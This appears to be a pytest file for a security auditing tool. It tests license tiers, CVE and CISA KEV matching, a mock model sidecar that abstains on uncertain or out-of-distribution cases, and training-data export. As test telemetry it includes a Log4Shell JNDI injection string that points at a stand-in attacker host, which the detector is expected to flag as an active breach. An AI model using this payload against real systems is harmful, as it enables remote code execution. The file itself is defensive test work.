"""Comprehensive tests for ShadowAudit x AXIOM-Engine Dual-Model & All-Tiers Integration:
1. All-tier unlock (Community, Startup, Growth, Enterprise, Partner) + inference vs retraining gate split
2. Read-only CVEMonitor + OfflineKEVMatcher (1,695 bundled CISA KEV advisories)
3. Dual-model AXIOM HTTP sidecar client (`shadow_audit` + `cve_triage`), API key auth, conformal `abstain`, OOD `is_ood`, and fallback
4. BYOD disposition training export (`mcp_stream`, `local_ai_stream`, `extensions_stream`, `processes_stream`, `label`)
5. Invariant 3 preservation: ISO 42001 `seal_version: 2` determinism untouched by CVE inventory & dual-model triage
"""
from __future__ import annotations

import http.server
import json
import threading
from pathlib import Path

from shadow_audit.aibom import generate_aibom
from shadow_audit.cli import build_parser
from shadow_audit.compliance import build_compliance_evidence
from shadow_audit.consolidator import consolidate_fleet_audits
from shadow_audit.disposition import Disposition, DispositionStore, finding_fingerprint
from shadow_audit.licensing import LicenseInfo, verify_license_key
from shadow_audit.monitors.cve_monitor import CVEMonitor, OfflineKEVMatcher
from shadow_audit.monitors.mcp_monitor import MCPServerEntry
from shadow_audit.triage.consolidator import consolidate_fleet_triage
from shadow_audit.triage.engine import AxiomTriageEngine
from shadow_audit.triage.gate import evaluate_fleet_readiness


# ---------------------------------------------------------------------------
# 1. All-Tier Unlock & Inference vs Retraining Gate Split
# ---------------------------------------------------------------------------
def test_all_tiers_unlock_axiom_inference_and_split_retraining_gate(tmp_path, capsys):
    # Community (unlicensed) + Startup + Growth + Enterprise + Partner all allow AXIOM triage
    unlicensed = verify_license_key("")
    assert unlicensed.tier == "community"
    assert unlicensed.allows_axiom_triage is True

    for tier in ("startup", "growth", "enterprise", "partner"):
        lic = LicenseInfo("lic_1", "Acme", tier, 25, "2028-01-01T00:00:00Z", True, "Active")
        assert lic.allows_axiom_triage is True

    # Readiness report exposes inference_ready=True on Day 1 while training_ready=False
    store = DispositionStore(tmp_path / "empty.jsonl")
    rep = evaluate_fleet_readiness(store, consolidated_audits=[{"host": "laptop-1", "findings": []}])
    assert rep.inference_ready is True
    assert rep.training_ready is False
    assert rep.is_ready is False
    assert any("Dual-Model Triage" in f for f in rep.unlocked_features)

    # CLI `triage train` respects the retraining gate when --force is omitted
    parser = build_parser()
    args = parser.parse_args(["triage", "train", "--store", str(tmp_path / "empty.jsonl"), "--drops-dir", str(tmp_path)])
    args.func(args)
    out = capsys.readouterr().out
    assert "Custom Retraining Gate: PENDING" in out


# ---------------------------------------------------------------------------
# 2. Read-Only CVE Monitor & Bundled Offline CISA KEV Matcher
# ---------------------------------------------------------------------------
def test_cve_monitor_read_only_and_offline_kev_matching():
    mcp = [
        MCPServerEntry(
            client="Cursor",
            config_path="/home/dev/.cursor/mcp.json",
            name="fs",
            command="npx",
            args=["-y", "@modelcontextprotocol/server-filesystem@0.6.2"],
            env_keys=[],
        )
    ]
    mon = CVEMonitor(include_os_packages=False)
    assets = mon.scan(mcp_servers=mcp)
    products = {(a.vendor, a.product, a.version) for a in assets}
    assert ("modelcontextprotocol", "server-filesystem", "0.6.2") in products
    assert any(a.product == "Python" for a in assets)

    # Verify bundled offline CISA KEV catalog loads >= 1,600 entries air-gapped
    matcher = OfflineKEVMatcher()
    assert len(matcher.vulnerabilities) >= 1600

    # Test KEV matching on explicit CVE candidate + version-ceiling filtering
    sample_kev = {
        "cveID": "CVE-2026-99999",
        "vendorProject": "Apache",
        "product": "Log4j",
        "vulnerabilityName": "Apache Log4j RCE",
        "shortDescription": "Apache Log4j versions prior to 2.17.1 allow remote code execution.",
        "requiredAction": "Apply updates per vendor instructions.",
        "cwes": ["CWE-502"],
    }
    assert matcher._version_potentially_affected("2.14.1", sample_kev) is True
    assert matcher._version_potentially_affected("2.17.1", sample_kev) is False
    assert matcher._version_potentially_affected("2.20.0", sample_kev) is False


# ---------------------------------------------------------------------------
# 3. Dual-Model AXIOM HTTP Sidecar (`shadow_audit` + `cve_triage`), Abstain & OOD
# ---------------------------------------------------------------------------
def _start_mock_axiom_sidecar(expected_api_key: str = "secret-axiom-key"):
    class SidecarHandler(http.server.BaseHTTPRequestHandler):
        def _check_auth(self) -> bool:
            key = self.headers.get("X-API-Key") or ""
            if key != expected_api_key:
                self.send_response(401)
                self.end_headers()
                self.wfile.write(b'{"detail":"Invalid API key"}')
                return False
            return True

        def do_GET(self):
            if self.path == "/readyz":
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.end_headers()
                self.wfile.write(json.dumps({
                    "ready": True,
                    "default_model": "shadow_audit",
                    "loaded_models": ["cve_triage", "shadow_audit"],
                }).encode())
                return
            if self.path == "/v1/models":
                if not self._check_auth():
                    return
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.end_headers()
                self.wfile.write(json.dumps({
                    "default_model": "shadow_audit",
                    "models": [
                        {"name": "shadow_audit", "backend": "onnx", "onnx_sha256_prefix": "1122334455667788"},
                        {"name": "cve_triage", "backend": "onnx", "onnx_sha256_prefix": "99aabbccddeeff00"},
                    ],
                }).encode())
                return
            self.send_response(404)
            self.end_headers()

        def do_POST(self):
            if not self._check_auth():
                return
            length = int(self.headers.get("Content-Length", "0"))
            body = json.loads(self.rfile.read(length).decode("utf-8"))
            records = body.get("records") or []

            if self.path == "/v1/models/shadow_audit/predict/batch":
                results = []
                for idx, _rec in enumerate(records):
                    if idx == 0:
                        # Host 0: OOD drift -> must NEVER be auto-dismissed as CLEAN!
                        results.append({
                            "prediction_id": 1,
                            "label": "CLEAN",
                            "confidence": 0.52,
                            "probabilities": {"ESCALATED": 0.48, "CLEAN": 0.52},
                            "abstain": True,
                            "decision_reason": "ABSTAIN_OOD_DRIFT",
                            "prediction_set": ["ESCALATED", "CLEAN"],
                            "is_ood": True,
                            "ood_score": 2.91,
                            "ood_threshold": 1.45,
                        })
                    else:
                        # Host 1: Conformal abstention -> must route to NEEDS_REVIEW!
                        results.append({
                            "prediction_id": 1,
                            "label": "CLEAN",
                            "confidence": 0.81,
                            "probabilities": {"ESCALATED": 0.19, "CLEAN": 0.81},
                            "abstain": True,
                            "decision_reason": "ABSTAIN_AMBIGUOUS_SET_SIZE_2",
                            "prediction_set": ["ESCALATED", "CLEAN"],
                            "is_ood": False,
                            "ood_score": 0.31,
                            "ood_threshold": 1.45,
                        })
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.end_headers()
                self.wfile.write(json.dumps({"model": "shadow_audit", "backend": "onnx", "count": len(results), "results": results}).encode())
                return

            if self.path == "/v1/models/cve_triage/predict/batch":
                results = []
                for rec in records:
                    assert "[TASK: ZERO_DAY_BREACH_DETECTION]" in rec.get("goal", "")
                    is_exploit = "jndi:" in rec.get("telemetry", "").lower()
                    results.append({
                        "prediction_id": 0 if is_exploit else 1,
                        "label": "ACTIVE_BREACH" if is_exploit else "BENIGN",
                        "confidence": 0.9775 if is_exploit else 0.9410,
                        "probabilities": {
                            "ACTIVE_BREACH": 0.9775 if is_exploit else 0.0590,
                            "BENIGN": 0.0225 if is_exploit else 0.9410,
                        },
                        "abstain": False,
                        "decision_reason": "ACCEPT_SINGLETON_SET",
                        "prediction_set": ["ACTIVE_BREACH" if is_exploit else "BENIGN"],
                        "is_ood": False,
                        "ood_score": 0.42,
                        "ood_threshold": 1.3376,
                    })
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.end_headers()
                self.wfile.write(json.dumps({"model": "cve_triage", "backend": "onnx", "count": len(results), "results": results}).encode())
                return

            self.send_response(404)
            self.end_headers()

        def log_message(self, format, *args):
            pass

    httpd = http.server.ThreadingHTTPServer(("127.0.0.1", 0), SidecarHandler)
    port = httpd.server_address[1]
    t = threading.Thread(target=httpd.serve_forever, daemon=True)
    t.start()
    return httpd, f"http://127.0.0.1:{port}"


def test_dual_model_sidecar_abstain_ood_and_fallback(tmp_path):
    httpd, sidecar_url = _start_mock_axiom_sidecar("my-sidecar-secret")
    try:
        audits = [
            {
                "host": "novel-agent-box",
                "findings": [{"category": "mcp", "rule_id": "MCP-001", "tool": "mystery-mcp", "risk": "low", "evidence": "unknown"}],
                "cve_candidates": [
                    {
                        "cve_id": "CVE-2021-44228",
                        "vendor": "Apache",
                        "product": "Log4j",
                        "version": "2.14.1",
                        "port": 8080,
                        "telemetry": "Zeek SIEM Log: flow -> port 8080. Payload: '${jndi:ldap://evil.example/a}'.",
                    }
                ],
            },
            {
                "host": "borderline-laptop",
                "findings": [{"category": "process", "rule_id": "PROC-001", "tool": "cursor", "risk": "low", "evidence": "cursor"}],
                "cve_candidates": [
                    {
                        "cve_id": "CVE-2025-24201",
                        "vendor": "Apple",
                        "product": "WebKit",
                        "version": "6.6.1",
                        "port": 8080,
                        "telemetry": "Zeek SIEM Log: GET /healthz HTTP/1.1 User-Agent: Kube-Probe",
                    }
                ],
            },
        ]

        engine = AxiomTriageEngine(server_url=sidecar_url, api_key="my-sidecar-secret")
        assert engine.execution_provider == "axiom-http-onnx"

        shadow_q = engine.adjudicate_batch(audits)
        assert shadow_q.execution_provider == "axiom-http-onnx"
        q_dict = shadow_q.to_dict()
        assert q_dict["summary"]["ood_flags"] == 1
        assert q_dict["summary"]["abstentions"] == 2
        # Neither OOD host nor conformal-abstain host may be silently marked CLEAN!
        for it in shadow_q.items:
            assert it.verdict in ("NEEDS_REVIEW", "ESCALATED")

        cve_q = engine.adjudicate_cve_batch(audits)
        assert cve_q.execution_provider == "axiom-http-onnx"
        assert cve_q.total_candidates == 2
        assert cve_q.active_breach_count == 1
        assert cve_q.benign_count == 1
        assert cve_q.items[0].verdict == "ACTIVE_BREACH"
        assert cve_q.items[0].cve_id == "CVE-2021-44228"
    finally:
        httpd.shutdown()
        httpd.server_close()

    # Now verify graceful fallback when sidecar is unreachable!
    offline_engine = AxiomTriageEngine(server_url="http://127.0.0.1:1")
    fallback_q = offline_engine.adjudicate_batch(audits)
    assert fallback_q.execution_provider in ("neural-slot-simd", "cpu", "cuda", "mps")
    fallback_cve = offline_engine.adjudicate_cve_batch(audits)
    assert fallback_cve.execution_provider == "kev-local-fallback"
    assert fallback_cve.total_candidates == 2


# ---------------------------------------------------------------------------
# 4. BYOD Disposition Export & Invariant 3 (ISO 42001 Seal Determinism)
# ---------------------------------------------------------------------------
def test_byod_stream_columns_and_iso42001_seal_determinism(tmp_path):
    finding = {"category": "mcp", "rule_id": "MCP-001", "tool": "fs-mcp", "risk": "high", "evidence": "npx fs@latest"}
    audit = {"host": "dev-01", "findings": [finding]}

    store = DispositionStore(tmp_path / "disp.jsonl")
    store.append(
        Disposition(
            fingerprint=finding_fingerprint(finding, "dev-01"),
            verdict="true_violation",
            analyst="sec@acme.com",
            host="dev-01",
            category="mcp",
            rule_id="MCP-001",
            tool="fs-mcp",
            rule_risk="high",
        )
    )
    rows = store.export_training_rows([audit])
    assert len(rows) == 1
    for col in ("mcp_stream", "local_ai_stream", "extensions_stream", "processes_stream", "label"):
        assert col in rows[0]
    assert "MCP-001" in rows[0]["mcp_stream"]
    assert rows[0]["local_ai_stream"] == "clean"
    assert rows[0]["label"] == 1

    # Verify Invariant 3: running dual-model triage never alters the ISO 42001 seal_version 2 digest
    drop_file = tmp_path / "audit_dev-01.json"
    aibom = generate_aibom("Acme", "dev-01", [], [], [], [])
    ev_before = build_compliance_evidence("Acme", "dev-01", [finding], aibom)
    drop_file.write_text(json.dumps({**audit, "aibom": aibom}), encoding="utf-8")

    fleet_before = consolidate_fleet_audits([drop_file], company_name="Acme")
    consolidate_fleet_triage([drop_file], out_dir=tmp_path / "out")
    ev_after = build_compliance_evidence("Acme", "dev-01", [finding], aibom)
    fleet_after = consolidate_fleet_audits([drop_file], company_name="Acme")

    assert ev_before["attestation"]["seal_version"] == 2
    assert ev_before["attestation"]["sha256_evidence_seal"] == ev_after["attestation"]["sha256_evidence_seal"]
    assert fleet_before["fleet_attestation"]["sha256_fleet_seal"] == fleet_after["fleet_attestation"]["sha256_fleet_seal"]
